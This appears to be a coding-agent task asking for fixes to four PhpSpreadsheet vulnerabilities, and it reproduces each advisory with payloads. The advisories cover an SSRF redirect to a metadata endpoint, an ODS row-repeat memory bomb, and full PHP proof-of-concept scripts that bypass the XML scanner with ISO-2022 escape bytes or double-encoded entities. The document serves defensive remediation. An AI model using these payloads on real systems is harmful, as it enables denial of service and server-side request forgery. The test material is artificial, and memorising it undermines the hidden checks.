Four security advisories were reported for the repository in `/work` (PhpSpreadsheet, a PHP library that reads and writes spreadsheet files). Fix all four vulnerabilities. Each advisory is reproduced below as reported, with the parts that point at the fix removed. Where a reader refuses a file, it must throw `PhpOffice\PhpSpreadsheet\Reader\Exception`, as the existing XML security scanner already does. Keep the existing public classes and methods working. Your work is checked with hidden regression tests for each problem and with the repository's existing test suite.

---

## 1. SSRF whitelist bypass via HTTP redirect in external image loading

### Summary
When a reader is configured with `setAllowExternalImages(true)` and an operator-supplied `isWhitelisted` callback (`setIsWhitelisted()`), the URL of an external image is validated against the callback **once**, on the initial URL only, and then fetched. A whitelisted host that returns an HTTP `302 Location:` redirect to an internal target is therefore followed by PHP's HTTP wrapper with **no re-validation of the redirect hop**, defeating the whitelist and yielding a blind SSRF from the server.

### Impact
Blind SSRF from the server: reach and trigger internal GET-driven endpoints, coarse internal reachability/port probing, and reach cloud-metadata endpoints. The fetched body is written to a temp file and checked to be an image (mime `image/*`, or `application/octet-stream` with `bin`/`emf` extension), only image dimensions are stored, and the temp file is deleted, so the response body is **not** exfiltrated (non-image responses fail the image check). This is a blind GET primitive, not full response read.

### Proof of Concept
1. Attacker server `https://trusted-whitelisted.example/redir.png` returns `302 Location: http://169.254.169.254/latest/meta-data/`.
2. `evil.xlsx` with `xl/drawings/_rels/drawing1.xml.rels`: `<Relationship ... Type=".../image" Target="https://trusted-whitelisted.example/redir.png" TargetMode="External"/>`.
3. Victim: `$r = new Xlsx(); $r->setAllowExternalImages(true)->setIsWhitelisted(fn($p)=>str_contains($p,'trusted-whitelisted.example')); $r->load('evil.xlsx');` -> the server-side GET is forced to the internal target despite the whitelist.

HTML-reader variant: `<img src="https://trusted-whitelisted.example/redir.png">` loaded via the HTML reader with the same reader settings.

---

## 2. ODS reader: unbounded number-rows-repeated, CPU and memory exhaustion (DoS)

### Summary
When PhpSpreadsheet loads an OpenDocument Spreadsheet (`.ods`), the ODS reader reads the `table:number-rows-repeated` attribute of a `<table:table-row>` with an unchecked `(int)` cast, then materialises one cell per repeated row. This value is **completely unbounded**, so a **single ~1.4 KB file** can instruct the reader to create up to **millions of cells**, exhausting memory (fatal OOM). No authentication, no special configuration, and the default read filter are required - any application that loads a user-supplied `.ods` is affected.

### Impact
**Memory exhaustion (single valued cell, repeated many rows):**
A non-null cell value with a huge `number-rows-repeated` attribute materialises millions of `Cell` objects → PHP fatal `Allowed memory size ... exhausted`.

**Example:**
- Payload: `<table:table-row table:number-rows-repeated="5000000">` (5 million rows)
- File size: 1.4 KB
- Memory consumed: ~256 MB (one Cell object per row)
- Result: OOM at default memory limit

### Reproduction
**Vulnerable payload (causes OOM):**

```xml
<table:table table:name="Sheet1">
 <table:table-row table:number-rows-repeated="5000000">
  <table:table-cell office:value-type="float" office:value="1">
   <text:p>1</text:p>
  </table:table-cell>
 </table:table-row>
</table:table>
```

### Required behaviour (stated for this task)
The ODS reader must validate the repeat counts it reads, `table:number-rows-repeated` and `table:number-columns-repeated`, both in `load()` and in `listWorksheetInfo()`. A count that would extend past the last row of a worksheet (1,048,576) or past its last column (XFD, 16,384) must make the reader throw `PhpOffice\PhpSpreadsheet\Reader\Exception` with a message that starts with `Invalid number-rows-repeated` (rows) or `Invalid number-columns-repeated` (columns), before the repeated rows or cells are created.

---

## 3. XML security scanner bypass via ISO-2022 escape sequences allows XXE and denial of service

### Summary
PhpSpreadsheet's XML security scanner, which rejects `<!DOCTYPE` before an XML part is parsed, only accounts for NULL byte (0x00) interleaving when detecting `<!DOCTYPE`. ISO-2022 escape sequences (0x1B bytes) inserted between the characters of the pattern break the match entirely, allowing DOCTYPE declarations with entity definitions to pass through undetected. This enables Denial of Service via quadratic entity expansion on **all PHP versions**, and XXE/SSRF on PHP < 8.0 or when `LIBXML_NOENT` is used. Any application using PhpSpreadsheet to process user-uploaded XLSX files is affected.

### Details
ISO-2022 escape sequences (e.g., `0x1B 0x28 0x42` for ISO-2022-JP) inserted between each character of `<!DOCTYPE` are not recognised by the scanner, which only expects optional `\0` between characters.

The XLSX reader extracts XML parts from the ZIP archive and passes each through the scanner before `simplexml_load_string()`. The XML parser strips the ESC bytes during charset normalization, producing a valid `<!DOCTYPE` declaration that the scanner never detected.

Seven ISO-2022 encoding variants bypass the scanner:
- ISO-2022-JP (`ESC ( B`)
- ISO-2022-JP-2 (`ESC $ B`)
- ISO-2022-KR (`ESC $ ) C`)
- ISO-2022-CN (`ESC $ ) A`)
- ISO-2022-CN-EXT (`ESC $ ) G`)
- ISO-2022-JP-2004 (`ESC $ ( Q`)
- ISO-2022-JP-MS (`ESC & @ ESC $ B`)

Internal entity expansion (quadratic blowup) is **not blocked** by libxml2 2.9+ defaults, making this directly exploitable for DoS on all modern PHP versions.

### PoC

Save the following as `poc_iso2022.php` in a directory with PhpSpreadsheet installed via Composer:

```php
<?php
require 'vendor/autoload.php';

// ESC ( B = ISO-2022-JP escape sequence (switch to ASCII)
$esc = "\x1b\x28\x42";

// Build <!DOCTYPE with ESC bytes between each character
$doctype = "<".$esc."!".$esc."D".$esc."O".$esc."C".$esc."T".$esc."Y".$esc."P".$esc."E";

// Internal entity for DoS (works on ALL PHP versions)
$entity_value = str_repeat('A', 100000);
$refs = str_repeat('&big;', 200);

$shared_strings = '<?xml version="1.0" encoding="UTF-8"?>' . "\n"
    . $doctype . ' sst [' . "\n"
    . '  <!ENTITY big "' . $entity_value . '">' . "\n"
    . ']>' . "\n"
    . '<sst xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" count="1" uniqueCount="1">'
    . '<si><t>' . $refs . '</t></si></sst>';

// Build minimal XLSX
$xlsx = new ZipArchive();
$xlsx->open('poc.xlsx', ZipArchive::CREATE | ZipArchive::OVERWRITE);
$xlsx->addFromString('[Content_Types].xml',
    '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
    .'<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
    .'<Default Extension="xml" ContentType="application/xml"/>'
    .'<Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>'
    .'<Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>'
    .'<Override PartName="/xl/sharedStrings.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sharedStrings+xml"/>'
    .'</Types>');
$xlsx->addFromString('_rels/.rels',
    '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
    .'<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/>'
    .'</Relationships>');
$xlsx->addFromString('xl/workbook.xml',
    '<?xml version="1.0"?><workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">'
    .'<sheets><sheet name="Sheet1" sheetId="1" r:id="rId1"/></sheets></workbook>');
$xlsx->addFromString('xl/_rels/workbook.xml.rels',
    '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
    .'<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"/>'
    .'<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/sharedStrings" Target="sharedStrings.xml"/>'
    .'</Relationships>');
$xlsx->addFromString('xl/worksheets/sheet1.xml',
    '<?xml version="1.0"?><worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">'
    .'<sheetData><row r="1"><c r="A1" t="s"><v>0</v></c></row></sheetData></worksheet>');
$xlsx->addFromString('xl/sharedStrings.xml', $shared_strings);
$xlsx->close();

echo "XLSX size: " . filesize('poc.xlsx') . " bytes\n";

// Load with PhpSpreadsheet
$mem_before = memory_get_usage(true);
$reader = new \PhpOffice\PhpSpreadsheet\Reader\Xlsx();
$reader->setReadDataOnly(true);
$spreadsheet = $reader->load('poc.xlsx');
$peak = memory_get_peak_usage(true);

echo "Peak memory: " . round($peak / 1024 / 1024, 1) . " MB\n";

$val = $spreadsheet->getActiveSheet()->getCell('A1')->getValue();
echo "Cell A1 length: " . strlen($val) . " bytes\n";
echo "Entity expansion: " . (strlen($val) > 10000 ? "CONFIRMED" : "not detected") . "\n";
```

Run: `php -d memory_limit=512M poc_iso2022.php`

**Expected result:** The scanner does not detect the DOCTYPE. The XLSX loads successfully. Internal entities expand, consuming ~45 MB of memory from a ~2 KB file.

*Note for this task:* in this environment the part above, which declares `encoding="UTF-8"`, is rejected as malformed XML and nothing expands. The bypass reproduces when `xl/sharedStrings.xml` starts with a UTF-8 byte order mark (`"\xEF\xBB\xBF"`) and declares `encoding="ISO-2022-JP"`.

### Impact

| Attack | PHP < 8.0 / libxml2 < 2.9 | PHP 8.x / libxml2 2.9+ |
|--------|---------------------------|------------------------|
| Denial of Service (quadratic blowup) | **Exploitable** | **Exploitable** |
| Local file read via SYSTEM entity | **Exploitable** | Blocked by default |
| SSRF via SYSTEM entity | **Exploitable** | Blocked by default |
| File read when LIBXML_NOENT is used | **Exploitable** | **Exploitable** |

Any application that accepts user-uploaded XLSX files and processes them with PhpSpreadsheet is vulnerable. The DoS impact is the most severe because it requires no special PHP configuration and works on all supported PHP versions. A 2 KB XLSX causes 45 MB peak memory usage (22,000:1 amplification ratio). Multiple concurrent uploads can exhaust server memory.

---

## 4. XML security scanner bypass via double-encoded entities (TOCTOU) allows XXE and denial of service

### Summary
The SpreadsheetML XML reader (`Reader\Xml`) scans file content **twice** through the XML security scanner, and each scan runs an entity-decoding callback **after** the pattern check. By double-encoding the `<` character as `&#38;#60;`, the first scan decodes `&#38;` to `&` (forming `&#60;`), and the second scan decodes `&#60;` to `<` (forming `<!DOCTYPE`). Neither scan's pattern check detects the `<!DOCTYPE` string because the callback runs after each check. This enables Denial of Service via entity expansion on **all PHP versions**, and XXE/SSRF on PHP < 8.0 or when `LIBXML_NOENT` is used.

### Details

The double-scan decode chain:

```
Raw file:       &#38;#60;!DOCTYPE
                         |
1st scan():     pattern check → no match (no "<" character)
                callback → decodes &#38; = &
                         |
Stored:         &#60;!DOCTYPE
                         |
2nd scan():     pattern check → no match (no "<" character)
                callback → decodes &#60; = <
                         |
Parser sees:    <!DOCTYPE ← never detected by either scan
```

### PoC

Save the following as `poc_toctou.php` in a directory with PhpSpreadsheet installed via Composer:

```php
<?php
require 'vendor/autoload.php';

// Double-encoded: &#38;#60; survives two scan() passes
// 1st scan callback: &#38; → & (forms &#60;)
// 2nd scan callback: &#60; → < (forms <!DOCTYPE)
$entity_value = str_repeat('A', 100000);
$refs = str_repeat('&big;', 200);

$xml = '<?xml version="1.0"?>' . "\n"
    . '<?mso-application progid="Excel.Sheet"?>' . "\n"
    . '&#38;#60;!DOCTYPE Workbook [' . "\n"
    . '  &#38;#60;!ENTITY big "' . $entity_value . '">' . "\n"
    . ']>' . "\n"
    . '<Workbook xmlns="urn:schemas-microsoft-com:office:spreadsheet"' . "\n"
    . '  xmlns:ss="urn:schemas-microsoft-com:office:spreadsheet">' . "\n"
    . '  <Worksheet ss:Name="Sheet1">' . "\n"
    . '    <Table><Row><Cell><Data ss:Type="String">' . $refs . '</Data></Cell></Row></Table>' . "\n"
    . '  </Worksheet>' . "\n"
    . '</Workbook>';

file_put_contents('poc.xml', $xml);
echo "File size: " . filesize('poc.xml') . " bytes\n";

$mem_before = memory_get_usage(true);
$reader = new \PhpOffice\PhpSpreadsheet\Reader\Xml();
echo "canRead: " . ($reader->canRead('poc.xml') ? 'true' : 'false') . "\n";
$spreadsheet = $reader->load('poc.xml');
$peak = memory_get_peak_usage(true);

echo "Peak memory: " . round($peak / 1024 / 1024, 1) . " MB\n";

$val = $spreadsheet->getActiveSheet()->getCell('A1')->getValue();
echo "Cell A1 length: " . strlen($val) . " bytes\n";
echo "Entity expansion: " . (strlen($val) > 10000 ? "CONFIRMED" : "not detected") . "\n";
```

Run: `php -d memory_limit=512M poc_toctou.php`

**Expected result:** The file loads successfully, bypassing both scan passes. Internal entities expand, consuming ~45 MB of memory. Cell A1 contains 32,767 bytes (PhpSpreadsheet's max cell length, confirming entity expansion).

**Hex variant:** Replace `&#38;#60;` with `&#38;#x3C;`; both are decoded the same way.

### Impact

| Attack | PHP < 8.0 / libxml2 < 2.9 | PHP 8.x / libxml2 2.9+ |
|--------|---------------------------|------------------------|
| Denial of Service (quadratic blowup) | **Exploitable** | **Exploitable** |
| Local file read via SYSTEM entity | **Exploitable** | Blocked by default |
| SSRF via SYSTEM entity | **Exploitable** | Blocked by default |
| File read when LIBXML_NOENT is used | **Exploitable** | **Exploitable** |

Any application that accepts user-uploaded SpreadsheetML XML files (recognized by the `<?mso-application progid="Excel.Sheet"?>` processing instruction) and processes them with PhpSpreadsheet's `Xml` reader is vulnerable.
